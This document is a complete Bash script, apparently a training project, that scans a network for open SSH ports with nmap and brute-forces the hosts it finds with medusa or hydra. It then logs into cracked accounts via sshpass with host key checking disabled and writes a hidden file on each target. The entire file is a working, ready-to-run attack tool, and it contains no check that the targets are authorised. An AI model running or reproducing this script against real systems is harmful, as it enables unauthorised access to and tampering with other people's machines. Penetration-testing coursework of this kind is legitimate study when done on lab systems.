#!/bin/bash

#The script will first check if the user is root "admin privaledge"
if [[ $(id -u) != "0" ]];
	then
		echo "The script must run with root account"
		exit 1
fi

#the script will open an audit folder and will take timestamps for file creations
mkdir audit 2> /dev/null
ts=$(date +'%H-%M-%d')
AF="./audit/$ts.audit_file.txt"
SAF="./audit/$ts.scan_audit_file.txt"
BAF="./audit/$ts.bf_audit_file.txt"
EF="./audit/$ts.audit_error_file.txt"
touch $AF

ssh_hosts=()
successful_hosts=()

#the script will check if the required tools for the script are installed
function nmap_check(){
	
	command -v nmap &> /dev/null
	if [[ $? = "0" ]];
		then
			echo "nmap is installed" >> $AF
		else
			echo "nmap is not installed, Now installing nmap..." >> $EF
			apt update ; apt install nmap -y 2>> $EF 1> /dev/null
	fi
}

function sshpass_check(){
		sshpass_path=$(which sshpass)
	if [[ -z $sshpass_path ]];
		then
			echo "sshpass is not installed, Now installing sshpass..." >> $EF
			apt update && apt install sshpass -y 2>> $EF 1> /dev/null
		else
			echo "sshpass is installed" >> $AF
	fi
}

function figlet_check(){
		command -v figlet &> /dev/null
		if [[ $? = "0" ]];
			then
				echo "figlet is installed" >> $AF
			else
				echo "figlet is not installed, Now installing figlet..." >> $EF
				apt update && apt install figlet -y 2>> $EF 1> /dev/null
		fi
}

function medusa_check(){
		command -v medusa &> /dev/null
		if [[ $? = "0" ]];
			then
				echo "medusa is installed" >> $AF
			else
				echo "medusa is not installed, Now installing medusa..." >> $EF
				apt update && apt install medusa -y 2>> $EF 1> /dev/null
		fi
}

function hydra_check(){
		command -v hydra &> /dev/null
		if [[ $? = "0" ]];
			then
				echo "hydra is installed" >> $AF
			else
				echo "hydra is not installed, Now installing hydra..." >> $EF
				apt update && apt install hydra -y 2>> $EF 1> /dev/null
		fi
}

function welcome(){
figlet "Welcome!"
echo "--------------------------------------------------"
}

function user_input1(){
#The script will collect target ip address from the user and validate the address
echo "The tool will scan the network/host to find running ssh services on your target.
[*] Please Enter an IP address for a network or a single target [net 192.168.80.0/24 or host 192.168.80.1]:"
read tip

if [[ $tip =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}(/[0-9]{1,2})?$ ]];
	then
		echo "your target IP/subnet is $tip" >> $AF
	else
		echo "your input is incorrect, please enter a valid ip address."
		echo "--------------------------------------------------"	
		echo "the user has entered incorrect input, please enter a valid ip address" >> $EF 
		user_input1
fi
}
function network_scanning (){
# The script will use 'Nmap' to scan the user's input IP address/subnet
		echo "The script will start to scan your target, please wait..
		results will be at the file in the path $SAF"
echo "--------------------------------------------------"

	
		nmap -PA 22 -p 22 -sV -O --open "$tip" -oG "$SAF" > /dev/null 2>&1
		while read line
		do
			if echo "$line" | grep -q "22/open/tcp"
				then
					host=$(echo "$line" | awk '{print $2}')
					ssh_hosts+=("$host")
			fi
		done < "$SAF"
		echo "SSH hosts found:"
		echo "SSH hosts found:" >> $AF
		
		for host in "${ssh_hosts[@]}"
			do
				echo "$host"
				echo "$host" >> $AF
		done
		
		if [[ ${#ssh_hosts[@]} = 0 ]]
			then
				echo "No SSH hosts were found."
				echo "No SSH hosts were found." >> $EF
				exit 1
		fi
		echo "--------------------------------------------------"
}
function user_input2 (){
#The script will ask you enter your users file path. if you do not enter, the script will use the built in credentials file
echo "The tool has found an open SSH port on your target/s and would like to start Brute forcing your target/s.
[*] Please enter your USERS file full directory or press 'ENTER' for built-in credentials:"
read users_file

if [[ -z "$users_file" ]];
	then
		users_file="/usr/share/wordlists/fasttrack.txt"
		echo "No file submitted. The tool will use the built-in users credentials file which is located at: $users_file"
		echo "No file submitted. The tool will use the built-in users credentials file which is located at: $users_file" >> $AF
		echo "--------------------------------------------------"
	elif
		[[ ! -f "$users_file" ]];
	then	
		echo "The path you entered was not found. Please type in a valid path to your users file: "
		echo "The path the user has entered for the users file was not found." >> $EF
		echo "--------------------------------------------------"
		user_input2
	else
		echo "Your file was submitted successfully! The tool will use your custom user credentials file which is located at: $users_file"
		echo "The users file was submitted successfully, The tool will use the users custom user credentials file which is located at: $users_file" >> $AF
		echo "--------------------------------------------------"
fi
}
function user_input3 (){
#The script will ask you enter your passwords file path. if you do not enter, the script will use the built in credentials file
echo "[*] Please enter your PASSWORDS file full directory or press ENTER for built-in credentials:"
read passwords_file

if [[ -z "$passwords_file" ]];
	then
		passwords_file="/usr/share/wordlists/fasttrack.txt"
		echo "No file submitted. The tool will use the built-in passwords credentials file which is located at: $passwords_file"
		echo "No file submitted. The tool will use the built-in passwords credentials file which is located at: $passwords_file" >> $AF
		echo "--------------------------------------------------"
	elif
		[[ ! -f "$passwords_file" ]];
	then	
		echo "The path you entered was not found. Please type in a valid path to your passwords file: "
		echo "The path for the passwords file the user has entered was not found." >> $EF
		echo "--------------------------------------------------"
		user_input3
	else
		echo "Your file was submitted successfully! The tool will use your custom password credentials file which is located at: $passwords_file"
		echo "The users file was submitted successfully, The tool will use the users custom password credentials file which is located at: $passwords_file" >> $AF
		echo "--------------------------------------------------"
fi
}
function bf_method(){
#The script will now ask the user if he wants to use hydra or medusa for brute forcing the target
read -p "The tool will start to Brute force your target.
[*] Please select which tool you prefer for the brute force attack: [1/2] 
1 = medusa | 2 = hydra: " bf_user_input

if [[ "$bf_user_input" = 1 ]];
	then
		echo "The tool will use medusa to brute force." >> $AF
		medusa_bf
	
	elif [[ "$bf_user_input" = 2 ]];
		then
			echo "The tool will use hydra to brute force." >> $AF
			hydra_bf
	else
		echo "your input is incorrect, please enter a valid brute force input."
		echo "your input is incorrect, please enter a valid brute force input." >> $EF
		bf_method
fi
}

function medusa_bf(){
#The script will now attempt to brute force your target using medusa
echo "The tool will start to Brute force your target, please wait..
		results will be at the file in the path $BAF"
	medusa -h $host -U $users_file -P $passwords_file -M ssh -f -R 10 >> "$BAF" 2>&1
	userfound=$(grep -i "ACCOUNT FOUND" "$BAF" | awk -F 'User: ' '{print $2}' | awk '{print $1}')
	passfound=$(grep -i "ACCOUNT FOUND" "$BAF" | awk -F 'Password: ' '{print $2}' | awk '{print $1}')
	if grep -q -i "ACCOUNT FOUND" "$BAF";
		then
			grep -i "ACCOUNT FOUND" "$BAF" 
			echo "SUCCESS! medusa has successfully brute forced your target."
			echo "SUCCESS! medusa has successfully brute forced your target." >> $AF
		else
			echo "--------------------------------------------------"
			echo "The tool was not able to brute force your target using the credentials list." >> $EF
			echo "The tool was not able to brute force your target using the credentials list."
			echo "--------------------------------------------------"
fi
}

function hydra_bf(){
#The script will now attempt to brute force your target using hydra
echo "The tool will start to Brute force your target, please wait..
		results will be at the file in the path $BAF"
	hydra -L $users_file -P $passwords_file ssh://$host >> "$BAF" 2>&1
	grep -B 1 -i "password found" "$BAF" | awk '{print $0}'
	
	userfound=$(grep -B 1 -i "password found" "$BAF" | awk -F 'login: ' '{print $2}' | awk '{print $1}')
	passfound=$(grep -B 1 -i "password found" "$BAF" | awk -F 'password: ' '{print $2}' | awk '{print $1}')
	if grep -q -i "password found" "$BAF";
		then
			echo "SUCCESS! hydra has successfully brute forced your target."
			echo "SUCCESS! hydra has successfully brute forced your target." >> $AF
		else
			echo "The tool was not able to brute force the target using the submitted credentials list." >> $EF
			echo "The tool was not able to brute force your target using the credentials list."
			echo "--------------------------------------------------"
fi
}

#The script will check if the brute force found a user, if not, it will continute to the next target (if there is)
function ensure_credentials(){
	if [[ -z "$userfound" ]];
		then
			echo "No credentials found, exiting."
			echo "No credentials found, exiting." >> $EF
			return 1
	fi
}

#The script will now run a predefined command 'whoami' and will create a file to test that the connection is valid
function ssh_command(){
	echo "--------------------------------------------------"
	echo "The tool will create a new hidden file on your target as a proof of concept that the script ran successfully."
	sshpass -p "$passfound" ssh -o StrictHostKeyChecking=no "$userfound"@"$host" '
	echo "[*] Your target user: $(whoami)"
	echo "[*] Creating hidden file (.hidden.txt)..."
	echo "My script has ran successfully :)" > .hidden.txt
	echo "[*] Reading the hidden file...:"
	cat .hidden.txt
	echo "--------------------------------------------------"
	' 2>/dev/null
	
	if [[ $? = 0 ]];
		then
			successful_hosts+=("$host")
			echo "The Target IP: $host has been successfully accessed." >> "$AF"
	fi
}

nmap_check
sshpass_check
figlet_check
medusa_check
hydra_check
welcome
user_input1
network_scanning
user_input2
user_input3

for host in "${ssh_hosts[@]}"
do
	userfound=""
	passfound=""
	echo "--------------------------------------------------"
	echo "Now processing host: $host"

bf_method

if ensure_credentials
	then
		ssh_command
fi
done
if [[ ${#successful_hosts[@]} = 0 ]];
	then
		echo "No hosts were successfully accessed."
	else
		echo "Successfully accessed hosts:"

    for host in "${successful_hosts[@]}"
		do
			echo "$host"
    done
fi
